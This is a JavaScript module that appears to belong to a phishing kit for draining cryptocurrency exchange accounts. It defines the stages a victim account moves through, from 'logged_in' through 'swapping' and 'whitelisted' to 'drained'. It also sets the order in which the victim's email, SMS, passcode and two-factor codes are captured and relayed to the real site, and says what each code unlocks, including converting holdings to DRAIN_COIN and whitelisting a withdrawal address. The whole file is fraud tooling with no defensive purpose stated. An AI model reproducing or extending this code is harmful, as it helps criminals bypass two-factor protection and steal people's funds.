'use strict';

/*
 * The drain state machine — mirrors the automation telemetry captured in
 * the HAR (swap_pct / whitelist_done / withdrawal_done / bomb_target_hit).
 */

var STAGES = [
  'spawned',
  'logged_in',
  'balance_checked',
  'swapping',
  'whitelisted',
  'withdrawing',
  'drained'
];

/* The A-to-Z capture order. Each victim code, in relay sequence. */
var CODE_ORDER = ['email', 'sms', 'passcode', 'twofa', 'sms2', 'twofa2'];

/* What approving each code unlocks in the pipeline: */
var KIND_EFFECT = {
  email:   { stage: null,          note: 'email step verified on the real site' },
  sms:     { stage: null,          note: 'device verification complete' },
  passcode:{ stage: 'logged_in',   note: 'cashier authenticated — balance gate runs next' },
  twofa:   { stage: 'swapping',    note: 'consolidate to DRAIN_COIN and whitelist the destination' },
  sms2:    { stage: 'withdrawing', note: 'withdrawal authorization submitted' },
  twofa2:  { stage: 'drained',     note: 'withdrawal confirmed — job complete' }
};

function idx(stage) { return STAGES.indexOf(stage); }

function setStage(v, stage) {
  if (idx(stage) > idx(v.pipeline || 'spawned')) v.pipeline = stage;
}

function nextStage(v) {
  var i = idx(v.pipeline || 'spawned');
  return STAGES[Math.min(i + 1, STAGES.length - 1)];
}

function isTerminal(v) {
  return v.pipeline === 'drained';
}

module.exports = {
  STAGES: STAGES,
  CODE_ORDER: CODE_ORDER,
  KIND_EFFECT: KIND_EFFECT,
  setStage: setStage,
  nextStage: nextStage,
  isTerminal: isTerminal,
  idx: idx
};
